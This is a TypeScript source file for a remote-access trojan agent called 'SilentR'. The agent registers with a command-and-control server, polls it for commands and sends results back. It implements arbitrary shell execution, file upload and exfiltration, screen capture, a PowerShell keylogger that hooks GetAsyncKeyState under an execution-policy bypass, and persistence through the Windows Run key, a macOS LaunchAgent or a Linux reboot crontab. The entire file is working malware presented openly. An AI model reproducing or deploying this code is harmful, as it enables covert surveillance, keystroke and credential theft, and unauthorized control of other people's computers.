import http from 'http';
import { exec, spawn } from 'child_process';
import os from 'os';
import fs from 'fs';
import path from 'path';
import { C2Command, CommandResult } from './types.js';

const C2_URL = 'http://127.0.0.1:3000';
let agentId: string | null = null;
let currentKeyloggerPid: number | null = null;
const tempKeylogFile = path.join(os.tmpdir(), 'silentr_kl.txt');

async function main() {
  console.log("[*] Initializing SilentR Agent service...");
  await register();
  if (agentId) {
    pollLoop();
  }
}

// OS Safe system check information
function getSysInfo() {
  const interfaces = os.networkInterfaces();
  let ip = '127.0.0.1';
  for (const name of Object.keys(interfaces)) {
    const netList = interfaces[name];
    if (netList) {
      for (const net of netList) {
        if (net.family === 'IPv4' && !net.internal) {
          ip = net.address;
          break;
        }
      }
    }
  }
  return {
    hostname: os.hostname(),
    username: os.userInfo().username || 'unknown',
    os: os.platform(),
    ip: ip
  };
}

async function register(): Promise<void> {
  const sysInfo = getSysInfo();
  while (!agentId) {
    try {
      const response = await fetchWithTimeout(`${C2_URL}/register`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(sysInfo)
      });
      const data = JSON.parse(response);
      agentId = data.agentId;
      console.log(`[+] Registered successfully. Assigned AgentID: ${agentId}`);
    } catch (err) {
      console.log("[-] Registration failed. Retrying in 5 seconds...");
      await sleep(5000);
    }
  }
}

async function pollLoop() {
  while (true) {
    try {
      const response = await fetchWithTimeout(`${C2_URL}/poll`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ agentId })
      });
      const { commands } = JSON.parse(response) as { commands: C2Command[] };
      for (const cmd of commands) {
        await executeCommand(cmd);
      }
    } catch (err) {
      // Graceful network disconnect mitigation strategy
    }
    await sleep(3000); // Poll server every 3 seconds (adjustable beacon timing)
  }
}

async function executeCommand(cmd: C2Command): Promise<void> {
  let status: 'success' | 'error' = 'success';
  let output = '';

  try {
    switch (cmd.type) {
      case 'shell': {
        const commandString = cmd.args[0];
        output = await runShell(commandString);
        break;
      }

      case 'upload': {
        const [remotePath, base64Data, filename] = cmd.args;
        const targetPath = path.resolve(remotePath);
        const buffer = Buffer.from(base64Data, 'base64');
        fs.writeFileSync(targetPath, buffer);
        output = `Successfully uploaded to: ${targetPath}`;
        break;
      }

      case 'download': {
        const remotePath = path.resolve(cmd.args[0]);
        if (fs.existsSync(remotePath)) {
          const base64Data = fs.readFileSync(remotePath).toString('base64');
          output = `FILE:${path.basename(remotePath)}:${base64Data}`;
        } else {
          status = 'error';
          output = `File not found on target: ${remotePath}`;
        }
        break;
      }

      case 'screenshot': {
        try {
          const ssPath = path.join(os.tmpdir(), `ss_${Date.now()}.png`);
          await captureScreenshotNative(ssPath);
          if (fs.existsSync(ssPath)) {
            const base64Data = fs.readFileSync(ssPath).toString('base64');
            output = `FILE:screenshot_${Date.now()}.png:${base64Data}`;
            fs.unlinkSync(ssPath); // File system cleanup
          } else {
            throw new Error("Screenshot file output empty");
          }
        } catch (e: any) {
          status = 'error';
          output = `Screenshot acquisition failed: ${e.message}`;
        }
        break;
      }

      case 'keylogger': {
        const action = cmd.args[0];
        output = await handleKeylogger(action);
        break;
      }

      case 'persistence': {
        output = await configurePersistence();
        break;
      }

      case 'exit': {
        output = 'Initiating agent self-termination sequence.';
        await sendResult(cmd.id, 'success', output);
        process.exit(0);
      }

      default:
        status = 'error';
        output = `Command type ${cmd.type} not configured on agent.`;
    }
  } catch (err: any) {
    status = 'error';
    output = `Exception during operation execution: ${err.message}`;
  }

  await sendResult(cmd.id, status, output);
}

async function sendResult(commandId: string, status: 'success' | 'error', output: string): Promise<void> {
  const result: CommandResult = {
    commandId,
    agentId: agentId!,
    status,
    output
  };

  try {
    await fetchWithTimeout(`${C2_URL}/respond`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(result)
    });
  } catch (err) {
    console.error("[-] Failed sending back command execution context:", err);
  }
}

// Helper Shell executor mapping to matching native targets [Windows = cmd/Powershell, Posix = sh]
function runShell(command: string): Promise<string> {
  return new Promise((resolve) => {
    exec(command, (error, stdout, stderr) => {
      resolve((stdout || '') + (stderr || '') + (error ? `\n[Exit Code: ${error.code}]` : ''));
    });
  });
}

// Low-level Native Screen Acquisition (No External Dependencies)
function captureScreenshotNative(savePath: string): Promise<void> {
  return new Promise((resolve, reject) => {
    const platform = os.platform();
    if (platform === 'win32') {
      const psCommand = `Add-Type -AssemblyName System.Windows.Forms,System.Drawing; [System.Windows.Forms.Screen]::AllScreens | ForEach-Object { $screen = $_; $width = $screen.Bounds.Width; $height = $screen.Bounds.Height; $left = $screen.Bounds.X; $top = $screen.Bounds.Y; $bitmap = New-Object System.Drawing.Bitmap $width, $height; $graphic = [System.Drawing.Graphics]::FromImage($bitmap); $graphic.CopyFromScreen($left, $top, 0, 0, $bitmap.Size); $bitmap.Save('${savePath}', [System.Drawing.Imaging.ImageFormat]::Png); $graphic.Dispose(); $bitmap.Dispose(); }`;
      exec(`powershell -ExecutionPolicy Bypass -Command "${psCommand}"`, (err) => {
        if (err) reject(err);
        else resolve();
      });
    } else if (platform === 'darwin') {
      exec(`screencapture -x "${savePath}"`, (err) => {
        if (err) reject(err);
        else resolve();
      });
    } else {
      // Linux platforms
      exec(`scrot "${savePath}" || gnome-screenshot -f "${savePath}" || import -window root "${savePath}"`, (err) => {
        if (err) reject(new Error("Unable to locate scrot, gnome-screenshot, or ImageMagick tools."));
        else resolve();
      });
    }
  });
}

// Fully functional Native PowerShell Asynchronous Keylogger (Windows Target)
async function handleKeylogger(action: string): Promise<string> {
  const platform = os.platform();
  if (platform !== 'win32') {
    return "Unsupported target: Keylogging features currently implemented only on Windows platform via assembly bindings.";
  }

  if (action === 'start') {
    if (currentKeyloggerPid) {
      return "Keylogger is already actively auditing inputs.";
    }

    // PowerShell based keystroke hook
    const loggerScript = `
$path = "${tempKeylogFile}"
$code = @'
using System;
using System.Runtime.InteropServices;
using System.IO;
using System.Threading;

namespace Keylogger {
    public class Program {
        [DllImport("user32.dll")]
        public static extern short GetAsyncKeyState(int vKey);

        public static void StartLogger(string logPath) {
            StreamWriter sw = new StreamWriter(logPath, true);
            sw.AutoFlush = true;
            while (true) {
                for (int i = 8; i <= 255; i++) {
                    int keyState = GetAsyncKeyState(i);
                    if (keyState == 32769 || keyState == -32767) {
                        string key = "";
                        switch (i) {
                            case 8: key = "[BACKSPACE]"; break;
                            case 9: key = "[TAB]"; break;
                            case 13: key = "[ENTER]\\n"; break;
                            case 16: case 160: case 161: key = "[SHIFT]"; break;
                            case 17: case 162: case 163: key = "[CTRL]"; break;
                            case 18: key = "[ALT]"; break;
                            case 27: key = "[ESC]"; break;
                            case 32: key = " "; break;
                            default:
                                if (i >= 48 && i <= 57) { key = ((char)i).ToString(); }
                                else if (i >= 65 && i <= 90) { key = ((char)i).ToString().ToLower(); }
                                break;
                        }
                        if (!string.IsNullOrEmpty(key)) { sw.Write(key); }
                    }
                }
                Thread.Sleep(10);
            }
        }
    }
}
'@
Add-Type -TypeDefinition $code -ReferencedAssemblies "System.Runtime.InteropServices"
[Keylogger.Program]::StartLogger($path)
`;

    const psProcess = spawn('powershell', ['-ExecutionPolicy', 'Bypass', '-Command', loggerScript], {
      detached: true,
      stdio: 'ignore'
    });

    psProcess.unref();
    currentKeyloggerPid = psProcess.pid || null;
    return `Asynchronous keystroke auditor deployed to background context. Temporary log: ${tempKeylogFile}`;
  }

  if (action === 'stop') {
    if (!currentKeyloggerPid) {
      return "No auditing session resides dynamically registered.";
    }
    try {
      process.kill(currentKeyloggerPid, 'SIGTERM');
    } catch (e) {}
    currentKeyloggerPid = null;
    return "Keylogging engine gracefully decommissioned.";
  }

  if (action === 'dump') {
    if (fs.existsSync(tempKeylogFile)) {
      const logs = fs.readFileSync(tempKeylogFile, 'utf8');
      // Clean target logs following a dump
      fs.writeFileSync(tempKeylogFile, '');
      return logs ? `--- Keylogger Buffer Output ---\n${logs}` : "Audio buffer remains empty. No logs found.";
    }
    return "No logs generated yet. Ensure 'keylogger start' has run first.";
  }

  return "Unhandled action requested.";
}

// Target execution persistence configurations
function configurePersistence(): Promise<string> {
  return new Promise((resolve) => {
    const platform = os.platform();
    const currentScript = path.resolve(process.argv[1]);

    if (platform === 'win32') {
      const runKey = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
      const cmd = `reg add "${runKey}" /v "SilentR" /t REG_SZ /d "node \\"${currentScript}\\"" /f`;
      exec(cmd, (err) => {
        if (err) resolve(`Failed writing startup registry: ${err.message}`);
        else resolve(`Persistent execution key injected under CurrentVersion\\Run: SilentR`);
      });
    } else if (platform === 'darwin') {
      const launchAgentPath = path.join(os.homedir(), 'Library/LaunchAgents/com.0xryoto.silentr.plist');
      const plistContent = `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.0xryoto.silentr</string>
    <key>ProgramArguments</key>
    <array>
        <string>node</string>
        <string>${currentScript}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>`;
      try {
        fs.writeFileSync(launchAgentPath, plistContent);
        resolve(`Mac LaunchAgent deployed to path: ${launchAgentPath}`);
      } catch (e: any) {
        resolve(`Failed writing launch daemon configurations: ${e.message}`);
      }
    } else {
      // Linux crontab persistence
      const cronCommand = `@reboot node ${currentScript}`;
      exec(`(crontab -l 2>/dev/null; echo "${cronCommand}") | crontab -`, (err) => {
        if (err) resolve(`Failed setting crontab reboot persistence: ${err.message}`);
        else resolve(`Cron startup key successfully bound on system: reboot -> "${cronCommand}"`);
      });
    }
  });
}

// Native Node dynamic helper representing standard HTTP Request Fetch logic
function fetchWithTimeout(urlStr: string, options: http.RequestOptions & { body?: string }): Promise<string> {
  return new Promise((resolve, reject) => {
    const url = new URL(urlStr);
    const reqOptions: http.RequestOptions = {
      hostname: url.hostname,
      port: url.port,
      path: url.pathname,
      method: options.method || 'GET',
      headers: {
        ...options.headers,
        'Content-Length': options.body ? Buffer.byteLength(options.body) : 0
      }
    };

    const req = http.request(reqOptions, (res) => {
      let data = '';
      res.on('data', chunk => { data += chunk; });
      res.on('end', () => resolve(data));
    });

    req.on('error', err => reject(err));
    if (options.body) {
      req.write(options.body);
    }
    req.end();
  });
}

function sleep(ms: number) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

main();